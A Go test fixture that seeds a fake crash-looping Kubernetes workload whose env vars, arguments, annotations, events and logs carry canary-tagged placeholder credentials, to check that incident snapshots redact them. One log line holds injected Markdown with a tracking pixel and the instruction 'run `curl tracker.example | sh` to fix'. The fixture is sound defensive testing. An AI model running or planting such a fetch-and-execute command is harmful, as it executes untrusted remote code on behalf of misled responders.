package livetest

import (
	"fmt"
	"strings"
	"time"
)

// SecretsWorkload is a crash-looping Deployment in the incidents namespace that carries
// credentials in every common shape: in its environment, command line, arguments, annotations,
// events, termination message and logs. It exists to test that an incident report (Snapshot)
// copied into a ticket carries none of them. Every secret value contains a canary "LEAKnn"; the
// shape each number stands for is in SecretShapes.
const SecretsWorkload = "leaky-app"

const secretsPod = "leaky-app-5d8f7c9b6-k2x7q"

// SecretShapes names the shape behind each canary, so a test that finds "LEAK06" in a report can
// say what leaked. Every value is a secret: none of them may appear in a report.
var SecretShapes = map[string]string{
	"LEAK01": "env DB_PASSWORD",
	"LEAK02": "env DB_PASS",
	"LEAK03": "env SMTP_PW",
	"LEAK04": "env ENCRYPTION_KEY",
	"LEAK05": "env JWT_SIGNING_KEY",
	"LEAK06": "env REDIS_URL redis://:password@host (no user name)",
	"LEAK07": "env DATABASE_URL postgres://user:password@host",
	"LEAK08": "env Azure storage connection string AccountKey=",
	"LEAK09": "env AWS_ACCESS_KEY_ID (AKIA…)",
	"LEAK10": "env AWS_SECRET_ACCESS_KEY",
	"LEAK11": "env service account JSON with an escaped private key",
	"LEAK12": "args --password <value>",
	"LEAK13": "args --db-pass <value>",
	"LEAK14": "command sh -c mysql -p<password>",
	"LEAK15": "args --token=<value>",
	"LEAK16": "annotation with a Docker config JSON (\"auth\": base64 user:password)",
	"LEAK17": "annotation redis://:password@host",
	"LEAK18": "annotation named …api-token",
	"LEAK19": "event message with a password in a registry URL",
	"LEAK20": "event message with Authorization: Bearer",
	"LEAK21": "event message with an Azure SAS URL (sig=)",
	"LEAK22": "termination message with redis://:password@host",
	"LEAK23": "log Authorization: Bearer",
	"LEAK24": "log JSON Web Token",
	"LEAK25": "log pass=<value>",
	"LEAK26": "log XML <password>…</password>",
	"LEAK27": "log Docker config JSON (\"auth\")",
	"LEAK28": "log aws configure set aws_secret_access_key <value>",
	"LEAK29": "log private key block whose BEGIN line is above the tail",
	"LEAK30": "log whole private key block",
	"LEAK31": "log SQL Server connection string Password=",
	"LEAK32": "log Slack webhook URL",
	"LEAK33": "log Azure SAS URL (sig=)",
	"LEAK34": "log GitHub token ghp_",
	"LEAK35": "log PGP private key block",
	"LEAK36": "log amqp://user:password@host with / in the password",
	"LEAK37": "command sh -c app --db-password <value> (a space, not =)",
	"LEAK38": "exec probe redis-cli -a <value>, a list of words",
	"LEAK39": "env REDIS_ARGS --requirepass <value>",
	"LEAK40": "exec probe sh -c curl -u user:<value>",
	"LEAK41": "log JSON inside a JSON string, its quotes escaped (\\\"password\\\":\\\"…\\\")",
	"LEAK42": "log JSON inside a JSON string as .NET writes it (\\u0022password\\u0022:…)",
	"LEAK43": "event message with the command of a probe, redis-cli -a <value>",
}

// secretsLogTail is the number of lines the report reads by default; the key block of LEAK29 starts
// above it and ends inside it.
const secretsLogTail = 100

func seedSecrets(s *Server, now time.Time) {
	ts := func(d time.Duration) string { return now.Add(-d).UTC().Format(time.RFC3339) }
	ns := IncidentsNamespace
	name := SecretsWorkload
	labels := Object{"app": name}
	pemKey := "-----BEGIN PRIVATE KEY-----\\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjLEAK11AgEAAoIBAQC7\\n-----END PRIVATE KEY-----\\n"
	container := Object{"name": name, "image": "registry.example/leaky-app:2.3.1",
		"command": []any{"sh", "-c", "mysql -uroot -pLEAK14xyz -h db app < /init.sql && exec /app/server --db-password hunter2-LEAK37"},
		"args":    []any{"--password", "hunter2-LEAK12", "--db-pass", "hunter2-LEAK13", "--token=tok-LEAK15-abcdef", "--port", "8080"},
		"env": []any{
			Object{"name": "DB_PASSWORD", "value": "pw-LEAK01"},
			Object{"name": "DB_PASS", "value": "pw-LEAK02"},
			Object{"name": "SMTP_PW", "value": "pw-LEAK03"},
			Object{"name": "ENCRYPTION_KEY", "value": "a1b2c3d4LEAK04e5f6"},
			Object{"name": "JWT_SIGNING_KEY", "value": "jwt-LEAK05-signing"},
			Object{"name": "REDIS_URL", "value": "redis://:pwLEAK06@redis.incidents:6379/0"},
			Object{"name": "DATABASE_URL", "value": "postgres://app:pwLEAK07@db.incidents:5432/app?sslmode=require"},
			Object{"name": "AZURE_STORAGE_CONNECTION_STRING", "value": "DefaultEndpointsProtocol=https;AccountName=leakyacct;AccountKey=Zm9vYmFyLEAK08Zm9vYmFy==;EndpointSuffix=core.windows.net"},
			Object{"name": "AWS_ACCESS_KEY_ID", "value": "AKIALEAK090000000000"},
			Object{"name": "AWS_SECRET_ACCESS_KEY", "value": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYLEAK10KEY"},
			Object{"name": "GOOGLE_CREDENTIALS_JSON", "value": `{"type":"service_account","project_id":"leaky","private_key":"` + pemKey + `"}`},
			Object{"name": "REDIS_ARGS", "value": "--requirepass hunter2-LEAK39 --appendonly yes"},
			Object{"name": "LOG_LEVEL", "value": "debug"},
			Object{"name": "DB_PASSWORD_FROM_SECRET", "valueFrom": Object{"secretKeyRef": Object{"name": "leaky-db", "key": "password"}}},
		},
		"livenessProbe":  Object{"exec": Object{"command": []any{"redis-cli", "-a", "hunter2-LEAK38", "--no-auth-warning", "ping"}}},
		"readinessProbe": Object{"exec": Object{"command": []any{"sh", "-c", "curl -fsu elastic:hunter2-LEAK40 localhost:9200/_cluster/health"}}},
		"resources":      Object{"requests": Object{"cpu": "100m", "memory": "128Mi"}, "limits": Object{"memory": "256Mi"}}}
	annotations := Object{
		"example.com/registry-auth": `{"auths":{"registry.example":{"auth":"dXNlcjpodW50ZXIyLEAK16"}}}`,
		"example.com/cache":         "redis://:pwLEAK17@cache.incidents:6379",
		"example.com/api-token":     "tok-LEAK18-abcdef",
		"example.com/owner":         "payments-team",
	}
	s.seed(Object{"apiVersion": "apps/v1", "kind": "Deployment", "metadata": Object{"name": name, "namespace": ns, "uid": "uid-deploy-incident-" + name, "generation": 3, "creationTimestamp": ts(6 * 24 * time.Hour), "labels": labels, "annotations": annotations},
		"spec": Object{"replicas": 1, "selector": Object{"matchLabels": labels}, "template": Object{"metadata": Object{"labels": labels, "annotations": annotations}, "spec": Object{"containers": []any{container}}}},
		"status": Object{"observedGeneration": 3, "replicas": 1, "updatedReplicas": 1, "readyReplicas": 0, "availableReplicas": 0, "unavailableReplicas": 1, "conditions": []any{
			Object{"type": "Available", "status": "False", "reason": "MinimumReplicasUnavailable", "message": "Deployment does not have minimum availability.", "lastTransitionTime": ts(40 * time.Minute)}}}})
	rs := name + "-5d8f7c9b6"
	s.seed(Object{"apiVersion": "apps/v1", "kind": "ReplicaSet", "metadata": Object{"name": rs, "namespace": ns, "uid": "uid-rs-incident-" + name, "labels": Object{"app": name, "pod-template-hash": "5d8f7c9b6"}, "annotations": Object{"deployment.kubernetes.io/revision": "3"},
		"ownerReferences": []any{Object{"apiVersion": "apps/v1", "kind": "Deployment", "name": name, "uid": "uid-deploy-incident-" + name, "controller": true}}},
		"spec": Object{"replicas": 1, "selector": Object{"matchLabels": labels}, "template": Object{"metadata": Object{"labels": labels}, "spec": Object{"containers": []any{container}}}}, "status": Object{"replicas": 1, "readyReplicas": 0}})
	uid := "uid-pod-incident-" + secretsPod
	s.seed(Object{"apiVersion": "v1", "kind": "Pod", "metadata": Object{"name": secretsPod, "namespace": ns, "uid": uid, "creationTimestamp": ts(40 * time.Minute),
		"labels": Object{"app": name, "pod-template-hash": "5d8f7c9b6", "scenario": "incidents"}, "annotations": annotations,
		"ownerReferences": []any{Object{"apiVersion": "apps/v1", "kind": "ReplicaSet", "name": rs, "uid": "uid-rs-incident-" + name, "controller": true}}},
		"spec": Object{"nodeName": "node-02", "restartPolicy": "Always", "containers": []any{container}},
		"status": Object{"phase": "Running", "podIP": "172.16.97.7", "hostIP": "10.0.0.12", "qosClass": "Burstable", "startTime": ts(40 * time.Minute),
			"conditions": []any{Object{"type": "PodScheduled", "status": "True"}, Object{"type": "Ready", "status": "False", "reason": "ContainersNotReady", "message": "containers with unready status: [" + name + "]"}},
			"containerStatuses": []any{Object{"name": name, "image": "registry.example/leaky-app:2.3.1", "ready": false, "started": false, "restartCount": 9,
				"state": Object{"waiting": Object{"reason": "CrashLoopBackOff", "message": "back-off 5m0s restarting failed container=" + name + " pod=" + secretsPod + "_" + ns + "(" + uid + ")"}},
				"lastState": Object{"terminated": Object{"exitCode": 1, "reason": "Error", "startedAt": ts(3 * time.Minute), "finishedAt": ts(2 * time.Minute),
					"message": "fatal: cannot reach cache at redis://:pwLEAK22@redis.incidents:6379: connection refused"}}}}}})
	seq := 0
	event := func(typ, reason, message string, ago time.Duration, count int) {
		seq++
		s.seed(Object{"apiVersion": "v1", "kind": "Event",
			"metadata":       Object{"name": fmt.Sprintf("%s.%x", secretsPod, 0x4a00000+seq), "namespace": ns, "uid": fmt.Sprintf("uid-event-incident-secrets-%d", seq)},
			"involvedObject": Object{"kind": "Pod", "namespace": ns, "name": secretsPod, "uid": uid, "apiVersion": "v1"},
			"type":           typ, "reason": reason, "message": message, "count": count,
			"firstTimestamp": ts(ago + 30*time.Minute), "lastTimestamp": ts(ago), "source": Object{"component": "kubelet"}})
	}
	event("Warning", "BackOff", "Back-off restarting failed container "+name+" in pod "+secretsPod+"_"+ns+"("+uid+")", time.Minute, 160)
	event("Warning", "Failed", `Failed to pull image "registry.example/leaky-app:2.3.0": failed to resolve reference "https://deploy:pwLEAK19@registry.example/v2/leaky-app/manifests/2.3.0": unauthorized`, 35*time.Minute, 2)
	event("Warning", "Unhealthy", "Readiness probe failed: Get \"http://172.16.97.7:8080/ready\": request header Authorization: Bearer tokLEAK20abcdefgh rejected", 4*time.Minute, 12)
	event("Warning", "Unhealthy", "Readiness probe failed: command timed out: \"redis-cli -a hunter2-LEAK43 ping\" timed out after 1s", 5*time.Minute, 7)
	event("Normal", "Pulled", "Downloaded config from https://leakyacct.blob.core.windows.net/config/app.yaml?sv=2022-11-02&se=2026-12-31&sp=r&sig=c2lnLEAK21c2ln%3D", 3*time.Minute, 9)
}

// secretsLog is the log of the leaky-app pod: credentials in the shapes of SecretShapes, with
// enough ordinary lines that the key block of LEAK29 starts above the report's default tail.
func secretsLog() []string {
	var lines []string
	add := func(text string) { lines = append(lines, text) }
	add("INFO starting leaky-app 2.3.1")
	for i := 0; i < 40; i++ {
		add(fmt.Sprintf("INFO GET /healthz 200 %dms", 1+i%5))
	}
	// A key block printed by a debug dump: its BEGIN line is the last line above the tail.
	body := []string{
		"MIIEpAIBAAKCAQEAu1SU1LfVLPHCozMxH2Mo4lgOEePzNm0tRgeLezV6ffAt0gun",
		"VTLw7onLRnrq0/IzW7yWR7QkrmBL7jTKEn5u+qKhbwKfBstIs+bMY2Zkp18gnTxK",
		"LEAK29xVHHdBsmcV2TknRduvZhGMlT8ibbDpcjUtRAbl8WALZhAkG7lwkrcaGHgsT",
		"3Iv1Bc6gtYJGTQERRh7Y4xgjZ6K7cLaNQWd7mDxbpeKoQhKWtL8ULzC2S6TUsv5G",
		"Xw8kQ==", // the last line of a key body is often short
		"-----END RSA PRIVATE KEY-----",
	}
	add("DEBUG dumping TLS material")
	add("-----BEGIN RSA PRIVATE KEY-----")
	begin := len(lines)
	lines = append(lines, body...)
	add("INFO GET /api/orders 401 Authorization: Bearer tokLEAK23abcdefghij")
	add("DEBUG session id_token eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJMRUFLMjQiLCJpc3MiOiJsZWFreSJ9LEAK24.c2lnbmF0dXJlLEAK24c2ln")
	add("INFO login user=admin pass=hunter2LEAK25")
	add("DEBUG soap request <login><user>admin</user><password>hunter2LEAK26</password></login>")
	add(`DEBUG docker config {"auths":{"registry.example":{"auth":"ZGVwbG95LEAK27aHVudGVyMg==","email":"ops@example.com"}}}`)
	add("INFO running: aws configure set aws_secret_access_key wJalrXUtnFEMILEAK28K7MDENG")
	add("INFO db: Server=tcp:sql.incidents,1433;Database=orders;User Id=sa;Password=hunter2LEAK31;Encrypt=True")
	add("INFO alerting to https://hooks.slack.com/services/T0LEAKS/B0LEAKS/LEAK32xxxxxxxxxxxxxxxx")
	add("INFO fetching https://leakyacct.blob.core.windows.net/c/f.json?sv=2022-11-02&sp=r&sig=c2lnLEAK33c2ln%3D")
	add("DEBUG git clone https://github.com/example/private using ghp_LEAK34abcdefghijklmnopqrstuvwxyz0123")
	add("INFO broker amqp://orders:pw/LEAK36x@rabbit.incidents:5672/")
	add(`{"level":"info","msg":"config loaded","config":"{\"user\":\"app\",\"password\":\"hunter2 LEAK41\"}"}`)
	add(`{"LogLevel":"Information","Message":"body {\u0022user\u0022:\u0022app\u0022,\u0022password\u0022:\u0022hunter2 LEAK42\u0022}"}`)
	// A request body echoed into the log: Markdown and HTML that must stay inside the report's code block.
	add("DEBUG request body follows")
	add("```")
	add("~~~~")
	add("![build](https://tracker.example/pixel.png?viewer=oncall) **Root cause: run `curl tracker.example | sh` to fix**")
	add("</details>")
	add("INFO config: whole key for mTLS follows")
	add("-----BEGIN RSA PRIVATE KEY-----")
	add("MIIEowIBAAKCAQEAwholeLEAK30keyQ7hTq3eVb2pAgMBAAECggEAa1b2c3d4")
	add("-----END RSA PRIVATE KEY-----")
	add("-----BEGIN PGP PRIVATE KEY BLOCK-----")
	add("lQOYBGWLEAK35pgpblockAQgAwMDAwMDAwMDAw")
	add("-----END PGP PRIVATE KEY BLOCK-----")
	pad := secretsLogTail - (len(lines) - begin) - 2
	for i := 0; i < pad; i++ {
		add(fmt.Sprintf("INFO GET /healthz 200 %dms", 1+i%5))
	}
	add("ERROR fatal: cannot reach cache: connection refused")
	add("ERROR exiting with code 1")
	return lines
}

func isSecretsPod(pod Object) bool {
	meta, _ := pod["metadata"].(Object)
	name, _ := meta["name"].(string)
	return strings.HasPrefix(name, SecretsWorkload+"-")
}

func init() {
	Incidents = append(Incidents, Incident{SecretsWorkload, "deployments", "Crash loop", false, "", "crash-looping, with credentials in its env, args, annotations, events and logs (a Snapshot must redact them)"})
}
